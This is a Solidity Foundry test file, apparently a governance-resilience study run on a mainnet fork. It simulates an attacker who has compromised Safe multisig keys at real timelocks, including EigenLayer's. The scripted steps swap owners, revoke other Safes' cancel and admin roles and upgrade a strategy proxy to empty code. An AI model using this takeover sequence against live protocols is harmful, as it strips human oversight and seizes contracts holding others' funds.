// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// What a timelock's other canceller can still do once an attacker holds enough keys of the Safe that orders there, and what the attacker's own order can take from others. Mainnet fork, block 26,740,000.
// Each owner approves from its own account, which stands for a forged signature. An owner that is a Safe does the same with its own owners.
interface Vm { function warp(uint256) external; function snapshotState() external returns (uint256); function revertToState(uint256) external returns (bool); function roll(uint256) external; function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function load(address, bytes32) external view returns (bytes32); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function nonce() external view returns (uint256); function approveHash(bytes32) external; function isOwner(address) external view returns (bool); function swapOwner(address, address, address) external;
    function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32);
    function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address payable, bytes calldata) external payable returns (bool); }
interface TL { function getMinDelay() external view returns (uint256); function hasRole(bytes32, address) external view returns (bool); function getRoleAdmin(bytes32) external view returns (bytes32); function cancel(bytes32) external; function grantRole(bytes32, address) external; function isOperationPending(bytes32) external view returns (bool);
    function hashOperationBatch(address[] calldata, uint256[] calldata, bytes[] calldata, bytes32, bytes32) external view returns (bytes32);
    function scheduleBatch(address[] calldata, uint256[] calldata, bytes[] calldata, bytes32, bytes32, uint256) external; function executeBatch(address[] calldata, uint256[] calldata, bytes[] calldata, bytes32, bytes32) external payable; }
interface PA { function upgrade(address, address) external; function getProxyImplementation(address) external view returns (address); }
contract Empty {}
contract Cancellers {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log(string s); event log_named_address(string k, address v); event log_named_uint(string k, uint256 v); event log_named_string(string k, string v);
    address constant ME = address(0xC0FFEE77); uint256 keys; string why;
    function setUp() public { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function plain(address a) internal view returns (bool) { return a.code.length < 24; }
    function pick(address[] memory o, uint256 n) internal view returns (address[] memory p) { p = new address[](n); uint256 k; for (uint256 r; r < 2; r++) for (uint256 i; i < o.length && k < n; i++) if (plain(o[i]) == (r == 0)) p[k++] = o[i]; }
    function sort(address[] memory q) internal pure returns (address[] memory p) { p = new address[](q.length); for (uint256 i; i < q.length; i++) p[i] = q[i]; for (uint256 i; i < p.length; i++) for (uint256 j = i + 1; j < p.length; j++) if (p[j] < p[i]) (p[i], p[j]) = (p[j], p[i]); }
    /// the accounts in q order the Safe to call to; false when the Safe refuses
    function exec(Safe s, address[] memory q, address to, bytes memory d, bool count) internal returns (bool ok) {
        bytes32 h = s.getTransactionHash(to, 0, d, 0, 0, 0, 0, address(0), address(0), s.nonce()); address[] memory p = sort(q); bytes memory g; why = "";
        for (uint256 i; i < p.length; i++) { if (plain(p[i])) { vm.prank(p[i]); try s.approveHash(h) { if (count) keys++; } catch Error(string memory e) { why = e; } } else if (!exec(Safe(p[i]), pick(Safe(p[i]).getOwners(), Safe(p[i]).getThreshold()), address(s), abi.encodeCall(Safe.approveHash, (h)), count)) why = "nested"; g = abi.encodePacked(g, uint256(uint160(p[i])), uint256(0), uint8(1)); }
        vm.prank(ME); try s.execTransaction{gas: 3000000}(to, 0, d, 0, 0, 0, 0, address(0), payable(address(0)), g) returns (bool r) { ok = r; } catch Error(string memory e) { why = string(abi.encodePacked(why, " / ", e)); } catch { why = "refused"; } }
    address constant CANC = address(uint160(0x055a8b2b65d0ab4e0c17a0168d032464b7e97bdf00 >> 8));
    address constant LOCK2 = address(uint160(0xcd425f44758a08baab3c4908f3e3de5776e45d7a00 >> 8));
    address constant LOCK3 = address(uint160(0x9240f61f843276cf9d269edb2c846dde9618471200 >> 8));
    address constant CANC3 = address(uint160(0x51d01bef8cbd894857b8b17d7a5e4252fe63833c00 >> 8));
    address constant LOCK4 = address(uint160(0x130ca661b9c0bcbcd1204adf9061a569d5e0ca2400 >> 8));
    address constant CANC4 = address(uint160(0xa916fd5252160a7e56a6405741de76dc0da5a0cd00 >> 8));
    address constant EL = address(uint160(0xc06fd4f821eac1ff1ae8067b36342899b57baa2d00 >> 8));
    address constant EX = address(uint160(0x369e6f597e22eab55ffb173c6d9cd234bd69911100 >> 8));
    address constant FEA = address(uint160(0xfea47018d632a77ba579846c840d5706705dc59800 >> 8));
    address constant BE1 = address(uint160(0xbe1685c81aa44ff9fb319dd389addd9374383e9000 >> 8));
    address constant STR = address(uint160(0x93c4b944d05dfe6df7645a86cd2206016c51564d00 >> 8));
    address constant PADM = address(uint160(0x8b9566ada63b64d1e1dcf1418b43fd1433b7244400 >> 8));
    bytes32 constant CAN = keccak256("CANCELLER_ROLE"); bytes32 constant PRO = keccak256("PROPOSER_ROLE"); bytes32 constant EXE = keccak256("EXECUTOR_ROLE"); address[] T; uint256[] V; bytes[] D;
    function add(address t, bytes memory d) internal { T.push(t); V.push(0); D.push(d); }
    function swapAll(Safe s) internal returns (address[] memory mine) { address[] memory o = s.getOwners(); uint256 n = s.getThreshold(); address[] memory old = pick(o, n); mine = new address[](n); for (uint256 i; i < n; i++) mine[i] = address(uint160(0xA77B0000 + i));
        for (uint256 i; i < n; i++) { address[] memory q = new address[](n); for (uint256 j; j < n; j++) q[j] = j < i ? mine[j] : old[j]; address[] memory w = s.getOwners(); address prev = address(1); for (uint256 j; j < w.length; j++) { if (w[j] == old[i]) break; prev = w[j]; } require(exec(s, q, address(s), abi.encodeWithSignature("swapOwner(address,address,address)", prev, old[i], mine[i]), false), "swap"); } }
    function put(Safe s, address[] memory k, TL t, bytes32 salt) internal returns (bytes32 id) { require(exec(s, k, address(t), abi.encodeCall(TL.scheduleBatch, (T, V, D, 0, salt, t.getMinDelay())), false), "order"); id = t.hashOperationBatch(T, V, D, 0, salt); require(t.isOperationPending(id), "not pending"); }
    function run(Safe s, address[] memory k, TL t, bytes32 salt) internal returns (bool) { return exec(s, k, address(t), abi.encodeCall(TL.executeBatch, (T, V, D, 0, salt)), false); }
    function other(address safe, address lock, address oth) internal {
        Safe s = Safe(safe); TL t = TL(lock); Safe o = Safe(oth); emit log_named_address("ordering Safe", safe); emit log_named_address("   timelock", lock); emit log_named_uint("   its wait, seconds", t.getMinDelay()); emit log_named_address("   the other Safe that may cancel", oth); emit log_named_uint("   keys it needs", o.getThreshold());
        address[] memory ok = pick(o.getOwners(), o.getThreshold()); address[] memory mine = swapAll(s); require(t.hasRole(CAN, oth), "no canceller");
        require(!exec(s, mine, lock, abi.encodeWithSignature("revokeRole(bytes32,address)", CAN, oth), false), "took the role directly"); emit log("1. the attacker can't take the right to cancel directly");
        add(lock, abi.encodeWithSignature("revokeRole(bytes32,address)", CAN, oth));
        for (uint256 i; i < 3; i++) { bytes32 id = put(s, mine, t, bytes32(i)); require(!run(s, mine, t, bytes32(i)), "ran early"); vm.warp(block.timestamp + t.getMinDelay() - 1); require(!run(s, mine, t, bytes32(i)), "ran early"); require(exec(o, ok, lock, abi.encodeCall(TL.cancel, (id)), false), "cancel"); require(!t.isOperationPending(id), "still pending"); vm.warp(block.timestamp + 2); require(!run(s, mine, t, bytes32(i)), "ran after the cancel"); emit log_named_uint("2. the attacker orders it in the timelock; the other Safe cancels in the last second before the wait ends; round", i + 1); }
        bytes32 k = put(s, mine, t, bytes32(uint256(9))); vm.warp(block.timestamp + t.getMinDelay()); require(run(s, mine, t, bytes32(uint256(9))), "run"); require(!t.hasRole(CAN, oth), "still has it"); emit log("3. once it doesn't cancel, the order runs and the right is gone");
        k = put(s, mine, t, bytes32(uint256(10))); require(!exec(o, ok, lock, abi.encodeCall(TL.cancel, (k)), false), "still cancels"); emit log("   its next cancel is refused"); }
    function test_cdd57d11() public { other(0xcdd57D11476c22d265722F68390b036f3DA48c21, address(uint160(0x9f26d4c958fd811a1f59b01b86be7dffc9d2076100 >> 8)), CANC); }
    function test_2aca7102() public { other(0x2aCA71020De61bb532008049e1Bd41E451aE8AdC, LOCK2, CANC); }
    function test_8165e519() public { other(0x8165e519a89209dA4264e876A81ad040388401bc, LOCK3, CANC3); }
    function test_d48b7e87() public { other(0xD48b7e87fDCCaCa7ea93F347755c799eBE0fD35F, LOCK4, CANC4); }
    /// EigenLayer: one order of the 3-of-5 Safe takes everything away from everyone else in the same transaction
    function test_eigen() public {
        Safe s = Safe(0x461854d84Ee845F905e0eCf6C288DDEEb4A9533F); TL t = TL(EL); Safe x = Safe(EX); Safe big = Safe(FEA); Safe can = Safe(BE1); bytes32 ADM = t.getRoleAdmin(PRO); address strat = STR; PA pa = PA(PADM);
        emit log_named_address("ordering Safe", address(s)); emit log_named_address("   timelock", address(t)); emit log_named_address("   the 9-of-13 Safe", address(big)); require(t.hasRole(ADM, address(big)) && t.hasRole(ADM, address(t)), "admins");
        address[] memory bk = pick(big.getOwners(), big.getThreshold()); address[] memory ck = pick(can.getOwners(), can.getThreshold()); address[] memory mine = swapAll(s); address code = address(new Empty());
        add(address(t), abi.encodeWithSignature("revokeRole(bytes32,address)", ADM, address(big))); add(address(t), abi.encodeWithSignature("revokeRole(bytes32,address)", CAN, address(can))); add(address(t), abi.encodeWithSignature("revokeRole(bytes32,address)", PRO, address(can)));
        bytes memory sig = abi.encodePacked(uint256(uint160(address(t))), uint256(0), uint8(1)); address[] memory xo = x.getOwners(); address prev = address(1); for (uint256 j; j < xo.length; j++) { if (xo[j] == address(big)) break; prev = xo[j]; }
        add(address(x), abi.encodeCall(Safe.execTransaction, (address(x), 0, abi.encodeWithSignature("swapOwner(address,address,address)", prev, address(big), ME), 0, 0, 0, 0, address(0), payable(address(0)), sig)));
        add(address(x), abi.encodeCall(Safe.execTransaction, (address(pa), 0, abi.encodeCall(PA.upgrade, (strat, code)), 0, 0, 0, 0, address(0), payable(address(0)), sig)));
        bytes32 id = put(s, mine, t, 0); require(!run(s, mine, t, 0), "early"); emit log("1. three keys place one order; it can't run yet"); { uint256 snap = vm.snapshotState(); require(exec(can, ck, address(t), abi.encodeCall(TL.cancel, (id)), false), "cancel"); emit log("   in the ten days the 3-of-6 Safe can cancel it"); vm.revertToState(snap); }
        { uint256 snap = vm.snapshotState(); require(exec(big, bk, address(t), abi.encodeWithSignature("revokeRole(bytes32,address)", EXE, address(s)), false), "strip"); vm.warp(block.timestamp + 864000); require(!run(s, mine, t, 0), "ran"); emit log("   and the 9-of-13 Safe can take the Safe's right to run it"); vm.revertToState(snap); }
        vm.warp(block.timestamp + 864000); require(run(s, mine, t, 0), "run"); require(pa.getProxyImplementation(strat) == code, "code"); emit log("2. after ten days it runs, all in one transaction: the strategy has new code");
        require(!t.hasRole(ADM, address(big)) && !x.isOwner(address(big)) && !t.hasRole(CAN, address(can)), "left"); emit log("   the 9-of-13 Safe is no admin of the timelock and no owner of the executing Safe any more");
        require(!exec(big, bk, address(t), abi.encodeCall(TL.grantRole, (PRO, address(big))), false), "granted"); emit log("3. the 9-of-13 Safe can't give itself a role in the timelock");
        bytes memory bs = abi.encodePacked(uint256(uint160(address(big))), uint256(0), uint8(1)); require(!exec(big, bk, address(x), abi.encodeCall(Safe.execTransaction, (address(pa), 0, abi.encodeCall(PA.upgrade, (strat, address(t))), 0, 0, 0, 0, address(0), payable(address(0)), bs)), false), "restored"); emit log("   and can't put the old code back"); }
    /// control: the same order without the admin role's removal leaves the 9-of-13 Safe a way back
    function test_eigen_role_kept() public { TL t = TL(EL); bytes32 ADM = t.getRoleAdmin(PRO); Safe big = Safe(FEA); address[] memory bk = pick(big.getOwners(), big.getThreshold()); Safe x = Safe(EX); address[] memory xo = x.getOwners(); address prev = address(1); for (uint256 j; j < xo.length; j++) { if (xo[j] == FEA) break; prev = xo[j]; } vm.prank(EX); x.swapOwner(prev, FEA, ME);
        require(exec(big, bk, EL, abi.encodeCall(TL.grantRole, (PRO, FEA)), false) && exec(big, bk, EL, abi.encodeCall(TL.grantRole, (EXE, FEA)), false), "grant"); ADM; add(EX, abi.encodeCall(Safe.execTransaction, (PADM, 0, abi.encodeCall(PA.upgrade, (STR, EL)), 0, 0, 0, 0, address(0), payable(address(0)), abi.encodePacked(uint256(uint160(EL)), uint256(0), uint8(1))))); put(big, bk, t, 0); vm.warp(block.timestamp + 864000); require(run(big, bk, t, 0), "run"); require(PA(PADM).getProxyImplementation(STR) == EL, "code"); emit log("without the removal of its admin role, the 9-of-13 Safe can order other code for the strategy, after ten days"); }
}
